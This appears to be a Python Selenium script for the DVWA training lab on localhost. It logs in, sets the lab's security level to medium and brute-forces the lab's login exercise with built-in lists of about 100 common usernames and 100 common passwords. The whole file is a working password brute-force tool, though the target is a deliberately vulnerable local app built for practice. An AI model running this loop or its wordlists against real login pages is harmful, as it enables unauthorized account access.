from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.common.exceptions import NoSuchElementException
from selenium.webdriver.support.select import Select
import time

common_usernames = [
    "admin", "user", "test", "guest", "root", "john", "jane", "alex", "michael", "chris",
    "david", "daniel", "josh", "jessica", "ashley", "mike", "emma", "emily", "sarah", "laura",
    "steve", "paul", "mark", "james", "luke", "jack", "nick", "robert", "brian", "tom",
    "charlie", "andrew", "sam", "will", "anna", "kate", "olivia", "sophie", "nina", "lily",
    "hannah", "zoe", "amy", "alex123", "admin1", "guest123", "user123", "user1", "test123",
    "john123", "jane_doe", "michael01", "chris99", "david88", "daniel7", "jessica22", "ashley_23",
    "mike_01", "emma09", "emily20", "sarah01", "laura2024", "steve99", "paul007", "mark21",
    "james_bond", "luke2020", "jack_theman", "nick_name", "rob77", "brian123", "tommy", "charlie1",
    "andy90", "samuel", "william", "annabelle", "katie", "olivia_m", "sophie_l", "nina1",
    "lilyrose", "hannah_b", "zoe2022", "amy_c", "user001", "demo_user", "test_user", "default",
    "superuser", "new_user", "hello123", "justme", "iloveyou", "coolguy", "cutie", "gamer01", "coder"
]

common_passwords = [
    "123456",  "123456789", "12345678", "12345", "1234567", "1234567890", "qwerty",
    "abc123", "111111", "123123", "admin", "password1", "1234", "iloveyou", "1q2w3e4r",
    "000000", "qwertyuiop", "123321", "password", "welcome", "654321", "superman", "dragon",
    "monkey", "letmein", "trustno1", "shadow", "sunshine", "football", "baseball", "master",
    "hello", "freedom", "whatever", "qazwsx", "login", "starwars", "passw0rd", "ninja",
    "batman", "zaq12wsx", "michael", "princess", "charlie", "jessica", "maggie", "buster",
    "soccer", "hockey", "pokemon", "test123", "admin123", "welcome1", "default", "access",
    "love123", "987654321", "123qwe", "1qaz2wsx", "iloveme", "abc12345", "trustme", "letmein123",
    "secret", "qwerty123", "pass1234", "q1w2e3r4", "asdfgh", "123abc", "1111", "mypass",
    "mypassword", "loveyou", "password!", "changeme", "password01", "hello123", "test", "freedom1",
    "1password", "0000", "admin1", "1q2w3e", "testtest", "adminadmin", "welcome123", "superuser",
    "simplepass", "notsecure", "thisisbad", "letmein1", "123456a", "a1b2c3", "azerty", "azertyuiop",
    "abcde", "easy123", "superpass", "login123"
]
driver = webdriver.Chrome()

def connect_to_dvwa():
    driver.get('http://localhost/DVWA')
    username = driver.find_element(By.NAME, "username")
    password = driver.find_element(By.NAME, "password")
    login_button = driver.find_element(By.NAME, "Login")

    username.clear()
    password.clear()

    username.send_keys('admin')
    password.send_keys('password')
    login_button.click()
    

def security_level():
    driver.get('http://localhost/DVWA/security.php')
    security = driver.find_element(By.NAME, 'security')
    
    select = Select(security)
    select.select_by_value('medium')
    
    confirm = driver.find_element(By.NAME, 'seclev_submit')
    confirm.click()  
    
    
connect_to_dvwa()
security_level()

driver.get('http://localhost/DVWA/vulnerabilities/brute/')


def try_credentials(username_value, psswrd_value):
    username = driver.find_element(By.NAME, "username")
    password = driver.find_element(By.NAME, "password")
    login_button = driver.find_element(By.NAME, "Login")

    username.clear()
    password.clear()

    username.send_keys(username_value)
    password.send_keys(psswrd_value)
    login_button.click()

    time.sleep(1)

    try:
        login_message = driver.find_element(By.TAG_NAME, "pre")
        if "Username and/or password incorrect." in login_message.text:
            return False
        else:
            return True 
    except NoSuchElementException:
        print("[INFO] Aucun message affiché ")
        return True

for user in common_usernames:
    for psswrd in common_passwords:
        if try_credentials(user, psswrd):
            print(f"Success {user} / {psswrd}")
            exit(0)
        else:
            continue
